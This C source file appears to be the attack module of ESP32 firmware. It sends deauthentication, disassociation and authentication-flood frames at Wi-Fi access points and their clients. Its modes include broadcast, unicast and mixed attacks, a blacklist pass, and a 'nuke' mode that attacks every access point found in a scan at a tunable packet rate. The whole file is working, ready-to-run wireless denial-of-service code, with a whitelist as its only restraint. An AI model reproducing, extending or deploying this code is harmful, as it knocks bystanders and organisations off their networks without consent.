#include "attack.h"

#include <string.h>
#include <inttypes.h>

#include "freertos/FreeRTOS.h"
#include "freertos/task.h"

#include "esp_timer.h"
#include "esp_log.h"

#include "io.h"
#include "frames.h"
#include "targets.h"
#include "acl.h"
#include "wifi_ctrl.h"
#include "ctl_mode.h"
#include "transport_ap.h"

static void restore_ap_after_attack(void)
{
    /* drop_remote_channels() switched the radio to STA-only. Restore APSTA
     * mode, the SoftAP config, its channel and the HTTP/TCP service so the
     * phone can reconnect after the attack. */
    transport_ap_resume_softap();
    wifi_ctrl_set_channel(6);
    if (!ctl_on(CTL_AP)) {
        ctl_set(CTL_AP, true);
    } else {
        transport_ap_start();
    }
}

static volatile bool s_running = false;
static TaskHandle_t  s_task = NULL;
static bool          s_is_nuke = false;

static uint32_t s_duration = 0;
static uint32_t s_started_us = 0;
static uint32_t s_pkts_24 = 0;
static uint32_t s_pkts_5  = 0;
static uint32_t s_pkts_bl = 0;

/* Quantified TX pacing: a target pps cap for the current run (0 = unlimited)
 * and the default used when a start command omits the pps argument. */
static uint32_t s_rate_default = 0;
static uint32_t s_rate_pps = 0;
static uint32_t s_rate_frames = 0;
static int64_t  s_rate_t0_us = 0;

static uint32_t now_sec(void)
{
    return (uint32_t)(esp_timer_get_time() / 1000000ULL);
}

/* Sleep until the cumulative frame count is on schedule for s_rate_pps.
 * Bursts are paced as a whole; a 40-frame burst at 50 pps yields ~800 ms
 * between bursts, so the average rate converges on the requested value. */
static void rate_pace(uint32_t sent)
{
    if (s_rate_pps == 0 || sent == 0) {
        return;
    }
    s_rate_frames += sent;
    int64_t target_us = (int64_t)s_rate_frames * 1000000LL / (int64_t)s_rate_pps;
    int64_t elapsed_us = esp_timer_get_time() - s_rate_t0_us;
    if (target_us > elapsed_us) {
        int64_t wait_ms = (target_us - elapsed_us + 999) / 1000;
        if (wait_ms > 0) {
            vTaskDelay(pdMS_TO_TICKS((uint32_t)wait_ms));
        }
    }
}

/* Hit one AP target with the chosen mode. Returns frames sent. */
static uint32_t attack_burst_for_ap(const target_ap_t *ap, attack_mode_t mode)
{
    if (acl_wl_contains(ap->bssid)) {
        /* whitelisted AP — never attack */
        return 0;
    }

    uint32_t sent = 0;

    /* If broadcast/disassoc and we have any whitelisted STAs that we know
     * are associated with this AP, we MUST downgrade to per-STA unicast so
     * the whitelist is honored. */
    bool downgrade_to_unicast = false;
    int sta_n = targets_sta_count();
    for (int i = 0; i < sta_n; i++) {
        target_sta_t s;
        if (targets_get_sta(i, &s) != 0) continue;
        if (memcmp(s.bssid, ap->bssid, 6) != 0) continue;
        if (acl_wl_contains(s.mac)) {
            downgrade_to_unicast = true;
            break;
        }
    }

    switch (mode) {
        case ATTACK_MODE_BROADCAST:
        case ATTACK_MODE_DISASSOC: {
            uint8_t subtype_disassoc = (mode == ATTACK_MODE_DISASSOC);
            if (downgrade_to_unicast) {
                for (int i = 0; i < sta_n; i++) {
                    target_sta_t s;
                    if (targets_get_sta(i, &s) != 0) continue;
                    if (memcmp(s.bssid, ap->bssid, 6) != 0) continue;
                    if (acl_wl_contains(s.mac)) continue;
                    if (subtype_disassoc) {
                        sent += frames_burst_disassoc(ap->channel, s.mac, ap->bssid);
                    } else {
                        sent += frames_burst_deauth(ap->channel, s.mac, ap->bssid);
                    }
                }
            } else {
                if (subtype_disassoc) {
                    sent += frames_burst_disassoc(ap->channel, MAC_BROADCAST, ap->bssid);
                } else {
                    sent += frames_burst_deauth(ap->channel, MAC_BROADCAST, ap->bssid);
                }
            }
            break;
        }
        case ATTACK_MODE_UNICAST: {
            target_sta_t s;
            if (targets_get_selected_sta(&s)) {
                if (!acl_wl_contains(s.mac) && !acl_wl_contains(s.bssid)) {
                    sent += frames_burst_deauth(s.channel, s.mac, s.bssid);
                }
            }
            break;
        }
        case ATTACK_MODE_AUTHFLOOD:
            sent += frames_burst_auth_flood(ap->channel, ap->bssid);
            break;
        case ATTACK_MODE_MIXED:
            if (downgrade_to_unicast) {
                for (int i = 0; i < sta_n; i++) {
                    target_sta_t s;
                    if (targets_get_sta(i, &s) != 0) continue;
                    if (memcmp(s.bssid, ap->bssid, 6) != 0) continue;
                    if (acl_wl_contains(s.mac)) continue;
                    sent += frames_burst_deauth(ap->channel, s.mac, ap->bssid);
                    sent += frames_burst_disassoc(ap->channel, s.mac, ap->bssid);
                }
            } else {
                sent += frames_burst_deauth(ap->channel, MAC_BROADCAST, ap->bssid);
                sent += frames_burst_disassoc(ap->channel, MAC_BROADCAST, ap->bssid);
            }
            sent += frames_burst_auth_flood(ap->channel, ap->bssid);
            break;
    }
    return sent;
}

/* Hit any blacklisted MAC seen in the sniffer's STA list, regardless of
 * which AP is currently selected. */
static uint32_t blacklist_pass(void)
{
    uint32_t sent = 0;
    int sta_n = targets_sta_count();
    for (int i = 0; i < sta_n; i++) {
        target_sta_t s;
        if (targets_get_sta(i, &s) != 0) continue;
        if (!acl_bl_contains(s.mac)) continue;
        if (acl_wl_contains(s.mac)) continue;  /* whitelist always wins */
        sent += frames_burst_deauth(s.channel, s.mac, s.bssid);
    }
    /* Also: any AP whose BSSID is on the blacklist gets a broadcast deauth. */
    int bl_n = acl_bl_count();
    for (int i = 0; i < bl_n; i++) {
        uint8_t mac[6];
        acl_kind_t kind;
        if (acl_bl_get(i, mac, &kind) != 0) continue;
        if (kind != ACL_KIND_BSSID) continue;
        if (acl_wl_contains(mac)) continue;
        /* We don't know its channel reliably; pull from the AP scan list. */
        int aps = targets_ap_count();
        for (int j = 0; j < aps; j++) {
            target_ap_t ap;
            if (targets_get_ap(j, &ap) != 0) continue;
            if (memcmp(ap.bssid, mac, 6) != 0) continue;
            sent += frames_burst_deauth(ap.channel, MAC_BROADCAST, ap.bssid);
            break;
        }
    }
    return sent;
}

static void attack_task(void *arg)
{
    (void)arg;
    s_started_us = (uint32_t)(esp_timer_get_time() / 1000000ULL);
    s_pkts_24 = s_pkts_5 = s_pkts_bl = 0;

    attack_mode_t mode = targets_get_mode();
    int n = targets_sel_count();

    io_log("attack: start mode=%s duration=%us  aps=%d\r\n",
           targets_mode_name(mode), (unsigned)s_duration, n);

    if (n == 0) {
        io_log("attack: no APs selected\r\n");
        restore_ap_after_attack();
        s_running = false;
        s_task = NULL;
        vTaskDelete(NULL);
        return;
    }

    uint32_t last_log = 0;

    while (s_running) {
        uint32_t elapsed = now_sec() - s_started_us;
        /* duration == 0 means run until explicitly stopped */
        if (s_duration > 0 && elapsed >= s_duration) break;

        /* Re-read each cycle so a `mode` change applies without restarting. */
        mode = targets_get_mode();

        int matched = 0;
        for (int i = 0; i < n && s_running; i++) {
            target_ap_t ap;
            if (targets_get_sel_ap(i, &ap) != 0) continue;
            matched++;
            uint32_t sent = attack_burst_for_ap(&ap, mode);
            if (ap.band_5ghz) s_pkts_5  += sent;
            else              s_pkts_24 += sent;
            rate_pace(sent);
            vTaskDelay(pdMS_TO_TICKS(5));
        }

        uint32_t bl = blacklist_pass();
        s_pkts_bl += bl;
        rate_pace(bl);
        vTaskDelay(pdMS_TO_TICKS(2));

        elapsed = now_sec() - s_started_us;
        if (elapsed - last_log >= 2) {
            last_log = elapsed;
            uint32_t total = s_pkts_24 + s_pkts_5 + s_pkts_bl;
            io_log("attack: %us  aps=%d  total=%" PRIu32 "  pps=%.0f\r\n",
                   (unsigned)elapsed, matched, total,
                   (float)total / (float)(elapsed > 0 ? elapsed : 1));
        }
    }

    uint32_t total_time = now_sec() - s_started_us;
    uint32_t total = s_pkts_24 + s_pkts_5 + s_pkts_bl;
    io_log("attack: stopped after %us  total=%" PRIu32 "  avg_pps=%.0f\r\n",
           (unsigned)total_time, total,
           (float)total / (float)(total_time > 0 ? total_time : 1));

    /* frames.c switches the radio to each target channel; bring the SoftAP
     * back to its own channel so the web UI/phone can reconnect. */
    restore_ap_after_attack();
    s_running = false;
    s_task = NULL;
    vTaskDelete(NULL);
}

/* NOTE (2026-11-28): all ROOT -> JAM MODE transmitters were removed:
 *   - "force" CH-energy (see docs/channel-jam-test-2026-11-28.md)
 *   - "pollute" beacon/probe/cts/data frame pollution
 * Both were removed after review because they either failed the effectiveness
 * gate (force) or only generated low-rate noise without a validated effect
 * (pollute). The deauth / nuke / start paths are unchanged. */

static void attack_nuke_task(void *arg)
{
    (void)arg;
    s_started_us = (uint32_t)(esp_timer_get_time() / 1000000ULL);
    s_pkts_24 = s_pkts_5 = s_pkts_bl = 0;

    int n = targets_ap_count();
    io_log("attack: start mode=nuke duration=%us  aps=%d\r\n",
           (unsigned)s_duration, n);

    if (n == 0) {
        io_log("nuke: no APs — run scan first\r\n");
        s_running = false;
        s_is_nuke = false;
        s_task = NULL;
        vTaskDelete(NULL);
        return;
    }

    uint32_t last_log = 0;

    while (s_running) {
        uint32_t elapsed = now_sec() - s_started_us;
        if (s_duration > 0 && elapsed >= s_duration) break;

        n = targets_ap_count();
        int matched = 0;
        for (int i = 0; i < n && s_running; i++) {
            target_ap_t ap;
            if (targets_get_ap(i, &ap) != 0) continue;
            matched++;
            uint32_t sent = attack_burst_for_ap(&ap, ATTACK_MODE_MIXED);
            if (ap.band_5ghz) s_pkts_5  += sent;
            else              s_pkts_24 += sent;
            rate_pace(sent);
            vTaskDelay(pdMS_TO_TICKS(3));
        }

        uint32_t bl = blacklist_pass();
        s_pkts_bl += bl;
        rate_pace(bl);
        vTaskDelay(pdMS_TO_TICKS(2));

        elapsed = now_sec() - s_started_us;
        if (elapsed - last_log >= 2) {
            last_log = elapsed;
            uint32_t total = s_pkts_24 + s_pkts_5 + s_pkts_bl;
            io_log("nuke: %us  aps=%d  pkts=%" PRIu32 "  pps=%.0f\r\n",
                   (unsigned)elapsed, matched, total,
                   (float)total / (float)(elapsed > 0 ? elapsed : 1));
        }
    }

    uint32_t total_time = now_sec() - s_started_us;
    uint32_t total = s_pkts_24 + s_pkts_5 + s_pkts_bl;
    io_log("attack: stopped after %us  total=%" PRIu32 "  avg_pps=%.0f\r\n",
           (unsigned)total_time, total,
           (float)total / (float)(total_time > 0 ? total_time : 1));

    wifi_ctrl_set_channel(6);   /* restore SoftAP channel after nuke */
    restore_ap_after_attack();
    s_running = false;
    s_is_nuke = false;
    s_task = NULL;
    vTaskDelete(NULL);
}

void attack_init(void)
{
    s_running = false;
    s_is_nuke = false;
    s_task = NULL;
}

/* Resolve the pps cap for a run: explicit argument wins, else the default
 * configured by `rate`; 0 means unlimited. */
static void configure_rate(uint32_t pps)
{
    if (pps == 0) {
        pps = s_rate_default;
    }
    if (pps > 5000) {
        pps = 5000;   /* clamp: far above the radio's practical deauth rate */
    }
    s_rate_pps = pps;
    s_rate_frames = 0;
    s_rate_t0_us = esp_timer_get_time();
    if (pps) {
        io_log("rate: %u pps\r\n", (unsigned)pps);
    }
}

void attack_set_rate(uint32_t pps)
{
    if (pps > 5000) pps = 5000;
    s_rate_default = pps;
    io_log("rate: default %u pps%s\r\n", (unsigned)pps,
           pps == 0 ? " (unlimited)" : "");
}

uint32_t attack_get_rate(void)
{
    return s_rate_default;
}

bool attack_nuke_start(uint32_t duration_seconds, uint32_t pps)
{
    if (s_running) { io_log("attack: already running\r\n"); return false; }
    if (!wifi_ctrl_radio_is_on()) { io_log("attack: wifi radio is off — run `wifi on`\r\n"); return false; }
    if (targets_ap_count() == 0) { io_log("nuke: no APs — run scan first\r\n"); return false; }
    /* 0 = 不限时（与 start 一致）；>3600 截断 */
    if (duration_seconds > 3600) duration_seconds = 3600;
    s_duration = duration_seconds;
    configure_rate(pps);
    s_is_nuke = true;
    s_running = true;
    if (xTaskCreate(attack_nuke_task, "nuke", 8192, NULL, 3, &s_task) != pdPASS) {
        s_running = false;
        s_is_nuke = false;
        io_log("nuke: task create failed\r\n");
        return false;
    }
    return true;
}

bool attack_start(uint32_t duration_seconds, uint32_t pps)
{
    if (s_running) {
        io_log("attack: already running\r\n");
        return false;
    }
    if (!wifi_ctrl_radio_is_on()) {
        io_log("attack: wifi radio is off — run `wifi on`\r\n");
        return false;
    }
    if (targets_sel_count() == 0) {
        io_log("attack: no APs selected\r\n");
        return false;
    }
    /* duration_seconds == 0 means run until stop */
    s_duration = duration_seconds;
    configure_rate(pps);
    s_running = true;
    /* Priority 3: below the serial RX task (8) and below the default app
     * task (5) so a running attack never starves the CLI. */
    if (xTaskCreate(attack_task, "attack", 8192, NULL, 3, &s_task) != pdPASS) {
        s_running = false;
        io_log("attack: task create failed\r\n");
        return false;
    }
    return true;
}

void attack_stop(void)
{
    if (!s_running) {
        io_log("attack: not running\r\n");
        return;
    }
    io_log("attack: stop requested\r\n");
    s_running = false;
}

bool attack_is_running(void)
{
    return s_running;
}

void attack_get_stats(attack_stats_t *out)
{
    if (!out) {
        return;
    }
    memset(out, 0, sizeof(*out));
    out->running = s_running;
    out->nuke = s_is_nuke;
    out->mode_name = s_is_nuke ? "nuke" : targets_mode_name(targets_get_mode());
    if (!s_running) {
        return;
    }
    out->elapsed_s = now_sec() - s_started_us;
    out->pkts_24 = s_pkts_24;
    out->pkts_5 = s_pkts_5;
    out->pkts_bl = s_pkts_bl;
    out->total_pkts = s_pkts_24 + s_pkts_5 + s_pkts_bl;
    out->pps = (float)out->total_pkts / (float)(out->elapsed_s > 0 ? out->elapsed_s : 1);
    out->rate_pps = s_rate_pps;
    out->targets = s_is_nuke ? targets_ap_count() : targets_sel_count();
}

void attack_print_status(void)
{
    if (!s_running) {
        io_log("status: idle  mode=%s\r\n", targets_mode_name(targets_get_mode()));
        return;
    }
    uint32_t elapsed = now_sec() - s_started_us;
    uint32_t total = s_pkts_24 + s_pkts_5 + s_pkts_bl;
    float pps = (float)total / (float)(elapsed > 0 ? elapsed : 1);
    const char *mname = s_is_nuke ? "nuke" : targets_mode_name(targets_get_mode());
    int aps = s_is_nuke ? targets_ap_count() : targets_sel_count();
    char rate[24] = "";
    if (s_rate_pps) {
        snprintf(rate, sizeof(rate), " target=%upps", (unsigned)s_rate_pps);
    }
    io_log("status: running  mode=%s  elapsed=%us  aps=%d  pkts=%" PRIu32 "  pps=%.0f%s\r\n",
           mname, (unsigned)elapsed, aps, total, pps, rate);
}
